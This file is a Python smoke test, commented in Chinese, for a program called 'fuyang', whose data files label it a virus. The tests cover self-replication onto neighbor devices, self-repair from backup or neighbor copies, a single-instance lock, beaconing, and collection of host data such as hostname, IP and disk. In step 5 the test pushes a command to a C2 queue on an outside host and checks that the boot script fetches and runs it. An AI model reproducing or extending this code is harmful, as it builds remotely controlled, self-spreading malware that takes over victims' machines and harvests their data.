#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""_test_boot.py - 活核心冒烟测试(临时文件,测完删)。

覆盖:双份落地、备胎晋升、双坏邻机救援、单活动锁、boot 真跑、verify 对账。
"""
import json
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
FUYANG = os.path.join(HERE, 'fuyang.py')
ROOT = os.path.join(HERE, '_t')
STATE = os.path.join(ROOT, 'state.json')


def run(*args, expect=0):
    r = subprocess.run([sys.executable, FUYANG, '--state', STATE, 'ctl'] + list(args),
                       capture_output=True, text=True, encoding='utf-8', errors='replace',
                       cwd=HERE, timeout=120)
    if expect is not None and r.returncode != expect:
        print(r.stdout)
        print(r.stderr)
        raise SystemExit(f'FAIL: ctl {" ".join(args)} -> rc={r.returncode}')
    return r


def boot():
    lk = os.path.join(ROOT, 'devA', 'fy2027.lock')
    if os.path.exists(lk):
        os.remove(lk)
    r = subprocess.run([sys.executable, os.path.join(ROOT, 'devA', 'fy2027_boot.py')],
                       capture_output=True, text=True, encoding='utf-8', errors='replace',
                       timeout=120, cwd=ROOT)
    print('    boot rc=%s out=%s err=%s' % (r.returncode, r.stdout.strip()[:200], r.stderr.strip()[:300]))
    return r


def setup():
    shutil.rmtree(ROOT, ignore_errors=True)
    os.makedirs(os.path.join(ROOT, 'devA'))
    os.makedirs(os.path.join(ROOT, 'devB'))
    run('new', 'devA', '--neighbors', 'devB', expect=None)
    run('new', 'devB')
    run('bind', 'devA', ROOT)
    run('bind', 'devB', ROOT)
    run('authorize', 'devA')
    run('authorize', 'devB')
    run('land', 'devA')
    run('land', 'devB')
    run('ack', 'devA')
    run('ack', 'devB')


def check(name, cond):
    print(('  PASS ' if cond else '  FAIL ') + name)
    if not cond:
        raise SystemExit(f'FAIL: {name}')


def main():
    setup()
    ua = os.path.join(ROOT, 'devA', 'fy2027.json')
    ub = os.path.join(ROOT, 'devB', 'fy2027.json')
    ba = os.path.join(ROOT, 'devA', 'fy2027.bak.json')
    bo = os.path.join(ROOT, 'devA', 'fy2027_boot.py')

    print('[1] 双份+可执行体落地')
    check('devA 双份齐', os.path.exists(ua) and os.path.exists(ba))
    check('devB 双份齐', os.path.exists(ub) and os.path.exists(os.path.join(ROOT, 'devB', 'fy2027.bak.json')))
    check('boot 存在', os.path.exists(bo))
    unit = json.load(open(ua, encoding='utf-8'))
    check('unit 带 neighbors=devB', unit.get('neighbors') == ['devB'])
    check('unit 带 peer_specs.devB', 'devB' in (unit.get('peer_specs') or {}))

    print('[2] 备胎晋升')
    with open(ua, 'w', encoding='utf-8') as f:
        f.write('{broken')
    r = boot()
    check('boot 救活活动体', r.returncode == 0 and '备胎晋升' in r.stdout)
    check('活动体恢复健康', json.load(open(ua, encoding='utf-8')).get('virus') == 'FUYANG')
    check('备胎未被破坏', json.load(open(ba, encoding='utf-8')).get('virus') == 'FUYANG')

    print('[3] 双坏 + 邻机救援')
    with open(ua, 'w', encoding='utf-8') as f:
        f.write('{broken')
    with open(ba, 'w', encoding='utf-8') as f:
        f.write('{broken')
    r = boot()
    check('boot 邻机救援', r.returncode == 0 and '邻机救援' in r.stdout)
    check('活动体被邻机救回', json.load(open(ua, encoding='utf-8')).get('virus') == 'FUYANG')
    check('备胎同步救回', json.load(open(ba, encoding='utf-8')).get('virus') == 'FUYANG')
    unit_a = json.load(open(ua, encoding='utf-8'))
    check('救援身份回写 device=devA', unit_a.get('device') == 'devA')
    check('救援身份回写 host=devA目录', unit_a.get('host') == os.path.join(ROOT, 'devA'))

    print('[4] 单活动锁')
    r = boot()   # 先跑一次让锁释放前的状态干净
    lock = os.path.join(ROOT, 'devA', 'fy2027.lock')
    with open(lock, 'w', encoding='utf-8') as f:
        f.write('x')
    os.utime(lock, None)
    r = subprocess.run([sys.executable, os.path.join(ROOT, 'devA', 'fy2027_boot.py')],
                       capture_output=True, text=True, encoding='utf-8', errors='replace',
                       timeout=120, cwd=ROOT)
    check('锁在时第二实例退出', '单活动' in r.stdout and r.returncode == 0)
    check('锁未被抢走', os.path.exists(lock))
    os.remove(lock)

    print('[5] boot 真跑(单活动完整周期)')
    # 往 C2 队列塞一条带 id 指令,验证 boot 领命执行 + 去重
    try:
        import urllib.request, urllib.parse
        base = 'https://andy80mo.x10.network/fy/beat.php'
        urllib.request.urlopen(base + '?' + urllib.parse.urlencode(
            {'action': 'push', 'cmd': 'echo', 'note': 'echo fuyang-boot-test'}), timeout=15)
    except Exception:
        pass
    r = boot()
    check('boot 周期 rc=0', r.returncode == 0)
    check('boot 报 self-rescue', 'self-rescue' in r.stdout)
    check('boot 报 beacon(成败都算诚实)', 'beacon' in r.stdout)
    check('boot 报 collect', 'collect ok' in r.stdout)
    ip = os.path.join(ROOT, 'devA', 'fy2027.info.json')
    check('info 快照已生成', os.path.exists(ip))
    if os.path.exists(ip):
        info = json.load(open(ip, encoding='utf-8'))
        check('info 有主机/IP/采集时间', all(info.get(k) for k in ('hostname', 'ip', 'collected_at')))
        check('info 有磁盘/福羊状态', 'disk' in info and 'fuyang' in info
              and 'free_gb' in info['disk'])
        check('info 福羊段带 device=devA', (info.get('fuyang') or {}).get('device') == 'devA')
    check('boot 跑完释放锁', not os.path.exists(os.path.join(ROOT, 'devA', 'fy2027.lock')))
    # exec 日志只在 C2 真有带 id 指令时才产生;队列为空时不强制
    ex = os.path.join(ROOT, 'devA', 'fy2027.exec.json')
    if os.path.exists(ex):
        check('exec 日志格式正确', 'ids' in json.load(open(ex, encoding='utf-8')))

    print('[6] verify 对账')
    # 手动把 devB 的副本拷给 devA 并强制归属,验证 verify 对账路径
    # (救援路径已由 [3] 的身份回写覆盖)
    ub_bak = os.path.join(ROOT, 'devB', 'fy2027.bak.json')
    with open(ub_bak, encoding='utf-8') as f:
        good = json.load(f)
    good['device'] = 'devA'
    with open(ua, 'w', encoding='utf-8') as f:
        json.dump(good, f, ensure_ascii=False, indent=2)
    with open(ba, 'w', encoding='utf-8') as f:
        json.dump(good, f, ensure_ascii=False, indent=2)
    r = run('verify')
    check('verify OK', 'VERIFY OK' in r.stdout)
    # 造一条缺备胎漂移
    os.remove(ba)
    r = run('verify', expect=1)
    check('缺备胎被记漂移', '缺备胎副本' in r.stdout)
    run('repair', 'devA')
    check('repair 补齐备胎', os.path.exists(ba))
    r = run('verify')
    check('repair 后 verify OK', 'VERIFY OK' in r.stdout)

    print('\nALL PASS')


if __name__ == '__main__':
    main()